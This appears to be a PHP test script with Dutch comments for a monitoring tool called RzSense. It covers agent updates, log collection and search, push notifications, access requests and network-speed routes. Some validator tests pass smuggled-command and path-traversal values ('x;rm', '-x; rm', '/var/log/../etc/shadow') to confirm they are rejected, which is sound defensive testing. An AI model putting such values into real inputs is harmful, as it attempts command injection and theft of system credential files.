$ipB = (int) db()->lastInsertId();
foreach ([$ipA, $ipB] as $ipH) {
    $tnSt->execute([$ipH, 'caps', json_encode(['mtr']), now()]);
    q("INSERT INTO checks (host_id, type, target, name, interval_sec, options) VALUES (?, 'path', '1.1.1.1', 'pad', 300, ?)", [$ipH, json_encode(['tp' => 1, 'tp_every' => 3600])]);
}
Paths::agentLines($ipA);
$ipReq1 = json_decode((string) q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$ipA])->fetchColumn(), true);
Paths::agentLines($ipA);
$ipReq2 = json_decode((string) q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$ipA])->fetchColumn(), true);
Paths::agentLines($ipB);
$ipReqB = q('SELECT vuln_upgrade_req FROM hosts WHERE id = ?', [$ipB])->fetchColumn();
Paths::cleanAgentData($ipA, now());   // de markering overleeft het opruimen na een rapport
$ipMark = q("SELECT 1 FROM agent_data WHERE host_id = ? AND metric = 'iperf_inst'", [$ipA])->fetchColumn();
q('DELETE FROM hosts WHERE id IN (?, ?)', [$ipA, $ipB]);
ok(($ipReq1['pkgs'] ?? null) === ['iperf3'] && ($ipReq1['mode'] ?? '') === 'install' && ($ipReq2['id'] ?? '') === ($ipReq1['id'] ?? 'x') && !$ipReqB && $ipMark,
    'iperf3: doorvoertest aan en het ontbreekt = de agent installeert het (één opdracht, niet opnieuw), zonder commando\'s als root niet');
q('DELETE FROM hosts WHERE id = ?', [$pdH]);
save_setting('path_unifi_cache', '');
// 1.175.0: TrueNAS 27 geeft via midclt geen temperaturen: dan uit de SMART-gegevens van de agent
Truenas::fromAgent(['id' => $tnH], ['version' => 'TrueNAS-27.0.0', 'at' => time(), 'temps' => []], $tnSt, now());
$tnSt->execute([$tnH, 'smart', json_encode([['dev' => '/dev/sda', 'temp' => 38], ['dev' => '/dev/nvme0', 'temp' => 57], ['dev' => '/dev/sdc', 'standby' => true], ['dev' => '/dev/x;y', 'temp' => 99]]), now()]);
[$smS, $smV, $smM] = $tc('temp', '', 50, 60);
$smD = Truenas::data($tnH);
ok($smS === STATUS_WARN && $smV === 57.0 && !str_contains((string) $smM, 'midclt') && ($smD['temps_from'] ?? '') === 'smart' && array_keys($smD['temps']) === ['nvme0', 'sda'],
    'TrueNAS: geen temperaturen via midclt, dan die uit SMART (slapende schijf en vreemde namen overgeslagen)');
q('DELETE FROM hosts WHERE id = ?', [$tnH]);

// 1.205.0: agents wachten tijdens een update van RzSense (aankondigen, vrijgave, samenvatting, geen "agent stil")
section('Update: agents wachten op de vrijgave');
q("INSERT INTO hosts (name, address, mode, enc_seen, agent_version, agent_seen) VALUES ('ci-uh1', '10.0.9.1', 'agent', 1, '1.82.0', NOW()), ('ci-uh2', '10.0.9.2', 'agent', 1, '1.82.0', NOW()), ('ci-uh3', '10.0.9.3', 'agent', 1, '1.81.0', NOW())");
$uh1 = (int) q("SELECT id FROM hosts WHERE name = 'ci-uh1'")->fetchColumn();
$uh2 = (int) q("SELECT id FROM hosts WHERE name = 'ci-uh2'")->fetchColumn();
$uhOld = (int) q("SELECT id FROM hosts WHERE name = 'ci-uh3'")->fetchColumn();
save_setting('update_hold_min', '5');
UpdateHold::announce(['backup' => true, 'by' => 'ci', 'at' => time()], '1.204.0', '1.205.0');
$uhH = UpdateHold::get();
$uhA = UpdateHold::forAgent(['id' => $uh1], true, []);
$uhPlain = UpdateHold::forAgent(['id' => $uh2], false, []);
$uhSt = Updater::status();
ok($uhH && in_array($uh1, $uhH['need'], true) && !in_array($uhOld, $uhH['need'], true) && empty($uhH['started'])
    && ($uhA['rz_hold']['id'] ?? '') === $uhH['id'] && ($uhA['rz_hold']['max'] ?? 0) > 280 && ($uhA['rz_hold']['max'] ?? 0) <= 300
    && $uhPlain === [] && ($uhSt['state'] ?? '') === 'queued' && ($uhSt['agents'] ?? []) === [1, 2],
    'update aangekondigd: alleen versleuteld en vanaf agent 1.82.0 (5 min); start pas als iedereen het weet (1 van 2)');
q("UPDATE hosts SET agent_seen = NOW() - INTERVAL 7 MINUTE WHERE id = ?", [$uh2]);
q("UPDATE hosts SET agent_seen = NOW() - INTERVAL 30 MINUTE WHERE id = ?", [$uhOld]);   // was al stil vóór de update
$uhCov = Checks::agentStale(q('SELECT * FROM hosts WHERE id = ?', [$uh2])->fetch()) === null
    && Checks::agentStale(q('SELECT * FROM hosts WHERE id = ?', [$uhOld])->fetch()) !== null;
// Gestart (zonder hulpdienst in de test), dan de nieuwe versie: klaar, de agent meldt zijn wachttijd
$uhH['started'] = time() - 50;
save_setting('update_hold', (string) json_encode($uhH));
$uhFin = UpdateHold::finished('1.204.0');
$uhAfter = UpdateHold::forAgent(['id' => $uh1], true, ['hold' => ['id' => $uhH['id'], 'since' => time() - 40, 'q' => 3]]);
$uhMsg = (string) UpdateHold::cron();
ok($uhCov && $uhFin && $uhAfter === [] && str_contains($uhMsg, '1.205.0') && str_contains($uhMsg, '3 metingen') && str_contains($uhMsg, 'ci-uh1')
    && UpdateHold::get() === null && !q("SELECT COUNT(*) FROM settings WHERE name LIKE 'update_hold_ack:%'")->fetchColumn(),
    'na de update: vrijgave (geen rz_hold), samenvatting met nagestuurde metingen, opgeruimd; tijdens de update geen "agent stil" (wel als hij al eerder stil was)');
q('DELETE FROM hosts WHERE id IN (?, ?, ?)', [$uh1, $uh2, $uhOld]);

// 1.206.0: bevestigen met een vinkje per rol, zolang het wachtwoord de laatste N minuten is ingevuld
section('Bevestigen bij acties');
$cfSess = $_SESSION ?? [];
$_SESSION = [];
save_setting('confirm_skip_admin', '1');
save_setting('confirm_skip_user', '0');
save_setting('confirm_grace_min', '60');
$cfAdmin = ['id' => 1, 'role' => 'admin'];
$cfUser = ['id' => 2, 'role' => 'user'];
$cfNoPw = Confirm::canSkip($cfAdmin, 'ISOLEREN');   // nog nooit wachtwoord ingevuld in deze sessie
Confirm::passwordEntered();
$cfOk = Confirm::canSkip($cfAdmin, 'ISOLEREN') && !Confirm::canSkip($cfAdmin, 'PASSKEY') && !Confirm::canSkip($cfAdmin, 'DOWNLOADEN') && !Confirm::canSkip($cfUser, 'ISOLEREN');
$_SESSION['pw_at'] = time() - 61 * 60;
$cfOld = Confirm::canSkip($cfAdmin, 'ISOLEREN');
save_setting('confirm_grace_min', '90');
$cfLonger = Confirm::canSkip($cfAdmin, 'ISOLEREN');
save_setting('confirm_skip_user', '1');
$_SESSION = ['lan_auto' => true];
$cfLan = Confirm::canSkip($cfUser, 'BLOKKEREN') && str_contains(Confirm::refusal($cfUser, 'BLOKKEREN'), 'BLOKKEREN');
$cfSt = Confirm::state($cfAdmin);
$_SESSION = $cfSess;
save_setting('confirm_skip_user', '0');
save_setting('confirm_grace_min', '60');
ok(!$cfNoPw && $cfOk && !$cfOld && $cfLonger && $cfLan && $cfSt['skip'] === true && in_array('UITLOGGEN', $cfSt['always'], true),
    'vinkje: beheerder ja (gebruiker uit), niet bij account-zaken, alleen binnen de ingestelde minuten na het wachtwoord, op het lokale netwerk altijd');

section('Logs verzamelen (1.210.0)');
$lsA = LogStore::save($ha, ['kind' => 'file', 'spec' => '/var/log/nginx/*.log', 'name' => 'nginx', 'level' => 2]);
$lsJ = LogStore::save($ha, ['kind' => 'journal', 'spec' => '']);
ok(is_int($lsA) && is_int($lsJ) && is_string(LogStore::save($ha, ['kind' => 'file', 'spec' => '/var/log/../etc/shadow']))
    && is_string(LogStore::save($ha, ['kind' => 'docker', 'spec' => 'x;rm']))
    && is_string(LogStore::save($ha, ['kind' => 'ha', 'spec' => 'addon:../x'])), 'bronnen: geldige paden en namen, geen .. of vreemde tekens');
$lsLines = LogStore::agentLines($ha);
ok(in_array("$lsA\tlogsrc\tfile\t/var/log/nginx/*.log\t2", $lsLines, true) && in_array("0\tlogship\t300", $lsLines, true), 'de agent krijgt de bronnen en elke 5 minuten');
$lsNow = time();
$lsRaw = "rzlogs1\tci-batch-1\t$lsNow\t0\t+0000\n"
    . "L\t$lsA\t$lsNow\t" . gmdate('Y-m-d H:i:s', $lsNow - 60) . " ERROR login mislukt voor jan@example.com password=hunter2 token=abcdef123456\n"
    . "L\t$lsJ\t$lsNow\t" . date('M j H:i:s', $lsNow) . " web sshd[1]: Accepted publickey for root\n"
    . "S\t$lsA\terr\t0\tbuiten LOG_DIRS\n";
$lsR1 = LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], $lsRaw);
$lsR2 = LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], $lsRaw);
$lsLast = LogStore::lastLines($lsA, 1)[0] ?? [];
ok($lsR1['stored'] === 2 && !empty($lsR2['dup']) && ($lsLast['level'] ?? 0) === 3 && str_contains($lsLast['msg'] ?? '', '••••@••••')
    && !str_contains($lsLast['msg'] ?? '', 'hunter2') && !str_contains($lsLast['msg'] ?? '', 'abcdef123456'),
    'pakketje: opgeslagen, dubbel niet nog eens, niveau herkend, wachtwoord, token en e-mail gemaskeerd');
ok(abs(strtotime($lsLast['ts'] ?? '') - ($lsNow - 60)) < 2 && (array_column(LogStore::sources($ha), 'status', 'name')['nginx'] ?? '') === 'err', 'tijd uit de regel (met de tijdzone van de server), status van de bron');
ok(LogStore::stamp('[07/Nov/2026:11:02:14 +0100] GET /', strtotime('2026-11-07 10:05:00 UTC')) === strtotime('2026-11-07 10:02:14 UTC')
    && LogStore::stamp('zomaar tekst', 123456789) === 123456789 && LogStore::level('WARNING: bijna vol') === 2 && LogStore::level('debug: x') === 0,
    'tijd en niveau: nginx-formaat, zonder tijd de tijd van lezen, warning en debug');
save_setting('logs_day_mb', '1');
$lsBig = "rzlogs1\tci-batch-2\t$lsNow\t0\t+0000\n" . str_repeat("L\t$lsA\t$lsNow\t" . str_repeat('x', 1000) . "\n", 1200);
$lsR3 = LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], $lsBig);
ok($lsR3['dropped'] > 0 && $lsR3['stored'] < 1200 && in_array("0\tlogpause\t" . strtotime('tomorrow'), LogStore::agentLines($ha), true), 'daglimiet: de rest weggegooid en de agent pauzeert tot middernacht');
save_setting('logs_day_mb', '200');
$lsOld = LogStore::table(date('Y-m-d', strtotime('-30 days')));
LogStore::purge();
ok(!in_array($lsOld, array_column(LogStore::dayTables(), 'name'), true) && in_array(LogStore::table(date('Y-m-d')), array_column(LogStore::dayTables(), 'name'), true),
    'opruimen: een dag ouder dan de bewaartermijn gaat weg, vandaag blijft');
$lsOv = LogStore::overview();
ok($lsOv['raw'] > 0 && $lsOv['used'] > 0 && $lsOv['rows'] >= 2, 'overzicht: opslag en aantallen');

section('Logs zoeken (1.211.0)');
$lsQ = LogStore::parseQuery('"Failed password" -deploy server:ci-a bron:nginx niveau:error /port \d+/');
ok($lsQ['words'] === ['failed password'] && $lsQ['not'] === ['deploy'] && $lsQ['hosts'] === ['ci-a'] && $lsQ['sources'] === ['nginx'] && $lsQ['level'] === 3 && $lsQ['re'] !== null,
    'zoekopdracht: zin, uitsluiten, server:, bron:, niveau: en regex');
ok(isset(LogStore::search(['q' => '/[kapot/'])['error']), 'een ongeldige regex geeft een foutmelding');
$lsNow2 = time();
$lsRaw2 = "rzlogs1\tci-zoek\t$lsNow2\t0\t+0000\n";
foreach (range(1, 30) as $i) {
    $lsRaw2 .= "L\t$lsA\t$lsNow2\t" . gmdate('Y-m-d H:i:s', $lsNow2 - 600 + $i * 10) . ($i % 3 ? " INFO gewone regel $i" : " ERROR Failed password for root regel $i") . "\n";
}
LogStore::ingest(['id' => $ha, 'name' => 'ci-a'], $lsRaw2);
$lsS = LogStore::search(['q' => '"failed password" regel', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60, 'limit' => 3]);
$lsS2 = LogStore::search(['q' => 'regel -failed', 'from' => $lsNow2 - 3600, 'to' => $lsNow2 + 60, 'level' => 1]);
ok($lsS['total'] === 10 && count($lsS['hits']) === 3 && str_contains($lsS['hits'][0]['msg'], 'regel 30') && $lsS['hits'][0]['ts'] > $lsS['hits'][1]['ts']
    && $lsS['levels'][3] === 10 && array_sum(array_merge(...$lsS['hist'])) === 10, 'zoeken: alle treffers geteld, de nieuwste eerst, per niveau en per tijdvak');
ok($lsS2['total'] === 20, 'uitsluiten en het niveaufilter (info)');
$lsC = LogStore::context($lsS['hits'][1]['ref']);
ok($lsC !== null && count($lsC['before']) === 3 && count($lsC['after']) === 3 && str_contains($lsC['after'][0]['msg'], 'regel 28'), 'regels eromheen: 3 ervoor en de regels erna');
ok(LogStore::search(['q' => 'regel server:bestaatniet', 'from' => $lsNow2 - 3600])['total'] === 0, 'server: die niet bestaat geeft niets');

section('Web Push apart bij rapporten en IDS (1.307.0)');
$wpR1 = Reports::clean('month', ['on' => 1, 'email' => 1, 'push' => 1]);
$wpR2 = Reports::clean('month', ['on' => 1, 'email' => 0, 'push' => 1, 'webpush' => 0]);
$wpR3 = Reports::clean('month', ['on' => 1, 'email' => 0, 'push' => 0, 'webpush' => 1]);
ok($wpR1['webpush'] === true && $wpR2['push'] && !$wpR2['webpush'] && !$wpR3['push'] && $wpR3['webpush'], 'rapport: Web Push volgt Push zolang er niets apart is gekozen; daarna los');
save_setting('ids_push_classic', '1'); save_setting('ids_push_web', '0');
ok(IdsPush::via('classic') && !IdsPush::via('web'), 'IDS-pushmeldingen: Pushover/ntfy en Web Push los aan en uit');
save_setting('ids_push_web', '1');
// IDS met alleen Web Push: Notify krijgt pushover=false; Pushover aan zonder sleutel (geen echt bericht) wordt dan niet gebruikt
save_setting('ids_push_classic', '0'); save_setting('pushover_enabled', '1'); save_setting('pushover_user', ''); save_setting('webpush_enabled', '0'); save_setting('webpush_fallback', '0');
$wpN = Notify::send('t', 'm', ['channels' => ['pushover' => IdsPush::via('classic'), 'webpush' => IdsPush::via('web'), 'email' => false, 'webhook' => false], 'status' => STATUS_CRIT, 'event' => 'problem', 'ids' => true]);
ok(!str_contains(implode(' ', $wpN['errors']), 'Pushover'), 'IDS alleen via Web Push: niet naar Pushover');
save_setting('ids_push_classic', '1'); save_setting('pushover_enabled', '0'); save_setting('webpush_enabled', '1'); save_setting('webpush_fallback', '1');

section('Agent stil: één melding met de reden (1.305.0)');
q("INSERT INTO hosts (name, address, mode, agent_seen) VALUES ('ci-stil', '10.0.0.88', 'agent', NOW() - INTERVAL 2 HOUR)");
$asH = (int) q("SELECT id FROM hosts WHERE name = 'ci-stil'")->fetchColumn();
q("INSERT INTO checks (host_id, name, type, target, interval_sec) VALUES (?, 'RAM', 'ram', '', 60), (?, 'CPU', 'cpu', '', 60), (?, 'Disk /', 'disk', '/', 60)", [$asH, $asH, $asH]);
$asC = q('SELECT type, id FROM checks WHERE host_id = ?', [$asH])->fetchAll(PDO::FETCH_KEY_PAIR);
ok(Checks::staleLead($asH) === (int) $asC['cpu'], 'agent stil: de CPU-check meldt het (ook als hij niet de eerste is)');
ok(str_contains(Checks::staleWhy(q('SELECT * FROM hosts WHERE id = ?', [$asH])->fetch()), 'geen weigeringen'), 'agent stil zonder weigeringen: dat staat erbij');
q("INSERT INTO agent_log (host_id, ip, reason, created_at) VALUES (?, '10.0.0.99', 'nieuw IP-adres 10.0.0.99 (bekend: 10.0.0.88)', NOW() - INTERVAL 90 MINUTE), (?, '10.0.0.99', 'nieuw IP-adres 10.0.0.99 (bekend: 10.0.0.88)', NOW() - INTERVAL 1 MINUTE)", [$asH, $asH]);
Monitor::runCheckById((int) $asC['cpu']);
Monitor::runCheckById((int) $asC['ram']);
Monitor::runCheckById((int) $asC['disk']);
$asS = q('SELECT type, status, last_message FROM checks WHERE host_id = ?', [$asH])->fetchAll(PDO::FETCH_UNIQUE);
ok((int) $asS['cpu']['status'] === STATUS_CRIT && str_contains($asS['cpu']['last_message'], 'Agent stil sinds') && str_contains($asS['cpu']['last_message'], 'geweigerd (2×')
    && str_contains($asS['cpu']['last_message'], 'nieuw IP-adres 10.0.0.99'), 'agent stil: de CPU-check is critical, met de reden (rapporten geweigerd: nieuw IP-adres)');
ok((int) $asS['ram']['status'] === STATUS_UNKNOWN && (int) $asS['disk']['status'] === STATUS_UNKNOWN && str_contains($asS['ram']['last_message'], 'gemeld bij de check CPU'),
    'agent stil: de andere checks zijn onbekend (geen muur van criticals)');
q('DELETE FROM hosts WHERE id = ?', [$asH]);

section('Push: Web Push als eigen kanaal, per apparaat, reserve via Pushover (1.302.0)');
$pmC = ['status' => STATUS_CRIT, 'event' => 'problem'];
$pmW = ['status' => STATUS_WARN, 'event' => 'problem'];
ok(Push::isCrit($pmC) && Push::isCrit(['status' => STATUS_OK, 'event' => 'recovery', 'previous' => STATUS_CRIT]) && !Push::isCrit($pmW)
    && !Push::isCrit(['status' => STATUS_OK, 'event' => 'recovery', 'previous' => STATUS_WARN]) && !Push::isCrit([]), 'push: critical en het herstel van een critical; een rapport zonder status niet');
ok(WebPush::deviceWants('all', $pmW) && WebPush::deviceWants('crit', $pmC) && !WebPush::deviceWants('crit', $pmW) && WebPush::deviceWants('ids', ['ids' => true] + $pmW)
    && !WebPush::deviceWants('ids', $pmC) && WebPush::deviceWants('crit', $pmW + ['force' => true]), 'web push per apparaat: alles, alleen critical, alleen IDS; de noodlink altijd');
// Oude meldregels zonder Web Push: Web Push volgt Pushover; daarna apart in te stellen
$pmCh = NotifyRules::cleanChannels(['warn' => ['pushover' => false, 'email' => true], 'crit' => ['pushover' => true], 'recovery' => ['pushover' => true, 'webpush' => false]]);
ok($pmCh['warn']['webpush'] === false && $pmCh['crit']['webpush'] === true && $pmCh['recovery']['webpush'] === false && $pmCh['recovery']['pushover'] === true,
    'meldregels: zonder Web Push volgt het Pushover; opgeslagen Web Push telt apart');
$pmSi = NotifyRules::cleanSysinfo(['net_new' => ['pushover' => true]], NotifyRules::sysinfo());
ok($pmSi['net_new']['webpush'] === true && array_key_exists('webpush', NotifyRules::sysinfo()['sec']), 'systeemmeldingen: Web Push volgt Pushover tot je het zelf kiest');
// Zonder echte diensten: Pushover en ntfy uit, Web Push aan maar zonder apparaat dat de melding wil
save_setting('pushover_enabled', '0'); save_setting('ntfy_enabled', '0'); save_setting('webpush_enabled', '1');
$pmUid = (int) q("SELECT id FROM users WHERE username = 'admin'")->fetchColumn();
q("INSERT INTO webpush_subs (user_id, endpoint, ep_hash, p256dh, auth, name, what) VALUES (?, 'https://fcm.googleapis.com/fcm/send/ci', ?, 'x', 'y', 'ci-telefoon', 'crit')", [$pmUid, hash('sha256', 'ci-wp')]);
$pmWid = (int) q("SELECT id FROM webpush_subs WHERE name = 'ci-telefoon'")->fetchColumn();
$pmWs = WebPush::send('t', 'm', 0, [], null, $pmW);
ok(!empty($pmWs['skipped']) && $pmWs['sent'] === 0, 'web push: apparaat met alleen critical krijgt geen warning (en er wordt niets verstuurd)');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => false, 'webpush' => true], 'status' => STATUS_WARN, 'event' => 'problem']);
ok($pmN['push'] === null && $pmN['push_skipped'] && $pmN['errors'] === [], 'melding: geen apparaat wil hem = niet gebruikt, geen fout');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => false, 'webpush' => false, 'email' => false], 'status' => STATUS_CRIT, 'event' => 'problem']);
ok($pmN['push'] === null && !$pmN['push_skipped'], 'melding: Web Push en Pushover allebei uitgevinkt = geen push');
// Web Push uit, Pushover ook uit: dan kan de reserve niet en staat er waarom
save_setting('webpush_enabled', '0');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => false, 'webpush' => true], 'status' => STATUS_CRIT, 'event' => 'problem']);
ok($pmN['push'] === false && str_contains(implode(' ', $pmN['errors']), 'Web Push'), 'melding: Web Push aangevinkt maar uit, zonder Pushover = niet verzonden, met de reden');
// Reserve: Pushover aan (zonder sleutel, dus zonder echt bericht): Web Push uit → toch via Pushover geprobeerd
save_setting('pushover_enabled', '1'); save_setting('pushover_user', ''); save_setting('pushover_token', ''); save_setting('webpush_fallback', '1');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => false, 'webpush' => true], 'status' => STATUS_WARN, 'event' => 'problem']);
ok(str_contains(implode(' ', $pmN['errors']), 'Pushover'), 'reserve: Web Push uit → de melding gaat via Pushover');
save_setting('webpush_fallback', '0');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => false, 'webpush' => true], 'status' => STATUS_WARN, 'event' => 'problem']);
ok(!str_contains(implode(' ', $pmN['errors']), 'Pushover') && str_contains(implode(' ', $pmN['errors']), 'Web Push'), 'reserve uit: niet via Pushover');
$pmN = Notify::send('t', 'm', ['channels' => ['pushover' => true, 'email' => false], 'status' => STATUS_WARN, 'event' => 'problem']);
ok(count(array_filter($pmN['errors'], static fn($e) => str_contains($e, 'Pushover'))) === 1, 'oude aanroep (alleen pushover): Pushover één keer, Web Push volgt zonder dubbel bericht');
save_setting('pushover_enabled', '0'); save_setting('webpush_fallback', '1');
ok(WebPush::setWhat($pmWid, 'ids', $pmUid, false) && !WebPush::setWhat($pmWid, 'raar', $pmUid, false) && !WebPush::setWhat($pmWid, 'all', $pmUid + 999, false)
    && WebPush::devices($pmUid)[0]['what'] === 'ids', 'web push: keuze per apparaat, alleen geldige keuzes en alleen je eigen apparaat');
q("DELETE FROM webpush_subs WHERE name = 'ci-telefoon'");
save_setting('webpush_enabled', '1');

section('Toegang aanvragen van buiten (1.327.0)');
$raSave = [$_SERVER['REMOTE_ADDR'] ?? null, $_SERVER['HTTP_USER_AGENT'] ?? null, setting('ids_geo_allowed', 'NL'), setting('stealth_requests', '1')];
$_SERVER['REMOTE_ADDR'] = '198.51.100.23';
$_SERVER['HTTP_USER_AGENT'] = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';
$_SERVER['HTTP_ACCEPT_LANGUAGE'] = 'nl-NL,nl;q=0.9';
save_setting('stealth_requests', '1');
ok(is_string(Stealth::requestAccess('S', [])), 'aanvragen: naam verplicht (minstens 2 tekens)');
ok(Stealth::requestAccess('Sanne <laptop>', ['tz' => 'Europe/Amsterdam', 'screen' => '1920×1080', 'platform' => 'Windows', 'touch' => '']) === null, 'aanvragen: met naam lukt');
$ra = q("SELECT * FROM device_requests WHERE created_ip = '198.51.100.23' ORDER BY id DESC LIMIT 1")->fetch();
$raInfo = json_decode((string) ($ra['info'] ?? ''), true) ?: [];
ok($ra && (int) $ra['asked'] === 1 && $ra['status'] === 'pending' && !str_contains((string) $ra['name'], '<') && ($raInfo['tz'] ?? '') === 'Europe/Amsterdam'
    && ($raInfo['lang'] ?? '') === 'nl-NL' && str_contains((string) ($raInfo['browser'] ?? ''), 'Windows'), 'aanvragen: op de lijst met naam (zonder < >), taal, tijdzone en browser');
save_setting('ids_geo_allowed', 'NL');
ok(Stealth::requestCountryOk('NL') && !Stealth::requestCountryOk('RU') && Stealth::requestCountryOk(null), 'aanvragen: alleen uit de landen bij Toegang (onbekend land: ja)');
Stealth::requestAccess('Twee', []); Stealth::requestAccess('Drie', []);
ok(is_string(Stealth::requestAccess('Vier', [])), 'aanvragen: hooguit 3 per IP per uur');
save_setting('stealth_requests', '0');
ok(is_string(Stealth::requestAccess('Uit', [])), 'aanvragen: uit = niet mogelijk');
// Toestaan voor een nieuwe gebruiker (zoals de API: gebruiker aanmaken, tijdelijk wachtwoord, dan toestaan)
Installer::saveUser('sanne_test', 'tijdelijk-ww-123', 'readonly');
$raUid = (int) q("SELECT id FROM users WHERE username = 'sanne_test'")->fetchColumn();
q('UPDATE users SET pw_must_change = 2 WHERE id = ?', [$raUid]);
ok(Stealth::approveRequest((int) $ra['id'], $raUid, 'Laptop Sanne', 'test') === null
    && (int) q('SELECT COUNT(*) FROM trusted_devices WHERE user_id = ? AND key_hash = ?', [$raUid, $ra['key_hash']])->fetchColumn() === 1
    && must_change_password(['id' => $raUid]), 'aanvragen: toestaan voor een nieuwe gebruiker: apparaat bij die gebruiker, eigen wachtwoord kiezen bij de eerste keer');
q("DELETE FROM device_requests WHERE created_ip = '198.51.100.23'");
q('DELETE FROM trusted_devices WHERE user_id = ?', [$raUid]);
q('DELETE FROM users WHERE id = ?', [$raUid]);
$_SERVER['REMOTE_ADDR'] = $raSave[0]; $_SERVER['HTTP_USER_AGENT'] = $raSave[1];
save_setting('ids_geo_allowed', $raSave[2]); save_setting('stealth_requests', $raSave[3]);

section('Netwerksnelheid (1.328.0)');
$nsMtr = NetSpeed::parseMtr("Start: 2026-11-26\nHOST: rz                Loss%   Snt   Last   Avg  Best  Wrst StDev\n  1.|-- 192.168.1.1   0.0%     5    0.5   0.6   0.4   0.9   0.1\n  2.|-- ???          100.0     5    0.0   0.0   0.0   0.0   0.0\n  3.|-- 1.1.1.1      0.0%     5    7.9   7.8   7.1   8.9   0.6\n");
ok(count($nsMtr) === 3 && $nsMtr[0]['ip'] === '192.168.1.1' && $nsMtr[0]['avg'] == 0.6 && $nsMtr[1]['ip'] === '' && $nsMtr[1]['avg'] === null && $nsMtr[2]['loss'] == 0.0,
    'mtr-rapport gelezen: hop, verlies en vertraging; ??? = geen antwoord');
$nsTr = NetSpeed::parseTraceroute("traceroute to 1.1.1.1 (1.1.1.1), 20 hops max\n 1  192.168.1.1  0.512 ms  0.433 ms  0.401 ms\n 2  * * *\n 3  * 84.116.200.1  3.1 ms  2.9 ms\n");
ok(count($nsTr) === 3 && $nsTr[0]['ip'] === '192.168.1.1' && abs($nsTr[0]['avg'] - 0.449) < 0.01 && $nsTr[1]['loss'] == 100.0 && $nsTr[2]['ip'] === '84.116.200.1' && $nsTr[2]['loss'] > 30,
    'traceroute gelezen: tijden, sterretjes als verlies, het IP ook na een sterretje');
ok(NetSpeed::idxMac('0.17.50.1.2.3') === '00:11:32:01:02:03' && NetSpeed::idxMac('1.0.17.50.1.2.3') === '00:11:32:01:02:03' && NetSpeed::idxMac('1.2.3') === null,
    'MAC uit de index van de MAC-tabel (ook met VLAN ervoor)');
// De standaardroute, één keer
NetSpeed::seed();
$nsR = NetSpeed::routes();
ok(count(array_filter($nsR, static fn($r) => $r['src'] === 'RzSense' && $r['dst_kind'] === 'internet')) >= 1, 'standaardroute RzSense → Internet');
// Een route vanaf een server met de agent: een eigen pad-check, alleen informatief
q("INSERT INTO hosts (name, address, mode) VALUES ('ns-bron', '198.51.100.61', 'agent'), ('ns-nas', '198.51.100.62', 'agent'), ('ns-switch', '10.99.0.2', 'remote'), ('ns-router', '10.99.0.1', 'remote')");
$nsH = q("SELECT name, id FROM hosts WHERE name LIKE 'ns-%'")->fetchAll(PDO::FETCH_KEY_PAIR);
$nsId = NetSpeed::save(['src_host_id' => $nsH['ns-bron'], 'dst_kind' => 'host', 'dst_host_id' => $nsH['ns-nas'], 'tp' => true, 'every_sec' => 21600], 'test');
$nsRow = q('SELECT * FROM speed_routes WHERE id = ?', [$nsId])->fetch();
$nsC = q('SELECT * FROM checks WHERE id = ?', [(int) $nsRow['check_id']])->fetch();
$nsO = json_decode((string) ($nsC['options'] ?? ''), true) ?: [];
ok($nsC && $nsC['type'] === 'path' && (int) $nsC['host_id'] === (int) $nsH['ns-bron'] && (int) $nsC['info_only'] === 1 && $nsC['target'] === '198.51.100.62'
    && !empty($nsO['tp']) && (int) $nsO['tp_host'] === (int) $nsH['ns-nas'] && Paths::opts($nsC)['tp_every'] === 21600, 'route vanaf een agent: pad-check (alleen info) met doorvoertest naar het doel, elke 6 uur');
$nsErr = static function (array $in): bool {
    try {
        NetSpeed::save($in, 'test');
        return false;
    } catch (InvalidArgumentException) {
        return true;
    }
};
ok($nsErr(['src_host_id' => $nsH['ns-switch'], 'dst_kind' => 'internet']) && $nsErr(['dst_kind' => 'addr', 'dst_addr' => '-x; rm']) && $nsErr(['src_host_id' => $nsH['ns-nas'], 'dst_kind' => 'host', 'dst_host_id' => $nsH['ns-nas']]),
    'route: bron moet RzSense of een agent zijn, een geldig adres, bron en doel niet hetzelfde');
ok(NetSpeed::delete($nsId, 'test') && !q('SELECT 1 FROM checks WHERE id = ?', [(int) $nsRow['check_id']])->fetchColumn(), 'route verwijderd: de pad-check gaat mee');
// Doorvoertest vanaf RzSense: de aanvraag bij het doel blijft staan na een rapport van dat doel
q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'speedreq:7', '{}', NOW() - INTERVAL 1 HOUR)", [$nsH['ns-nas']]);
Paths::cleanAgentData((int) $nsH['ns-nas'], now());
ok((bool) q("SELECT 1 FROM agent_data WHERE host_id = ? AND metric = 'speedreq:7'", [$nsH['ns-nas']])->fetchColumn(), 'doorvoertest vanaf RzSense: de aanvraag bij het doel blijft staan (agent start de ontvanger)');
// De keten vanaf RzSense, met SNMP van een switch en de router, en de snelheidstest
q("DELETE FROM net_devices WHERE ip IN ('10.99.0.1', '10.99.0.20')");
q("INSERT INTO net_devices (mac, ip, kind, status, first_seen, last_seen) VALUES ('02:00:00:00:00:01', '10.99.0.1', 'router', 'known', NOW(), NOW())");
$nsPut = static fn($h, $v) => q("INSERT INTO agent_data (host_id, metric, value, updated_at) VALUES (?, 'speed_snmp', ?, NOW()) ON DUPLICATE KEY UPDATE value = VALUES(value)", [$h, json_encode($v)]);
$nsPut($nsH['ns-switch'], ['at' => time(), 'if' => ['5' => ['n' => 'Port 5', 'a' => '', 's' => 100, 'up' => true, 'e' => 3], '1' => ['n' => 'Port 1', 'a' => '', 's' => 1000, 'up' => true, 'e' => 0]],
    'fdb' => ['02:00:00:00:00:20' => '5', '02:00:00:00:00:01' => '1'], 'max' => ['5' => 1000, '1' => 1000]]);
$nsPut($nsH['ns-router'], ['at' => time(), 'if' => ['2' => ['n' => 'wan', 'a' => '', 's' => 1000, 'up' => true, 'e' => 0]], 'fdb' => [], 'max' => ['2' => 1000]]);
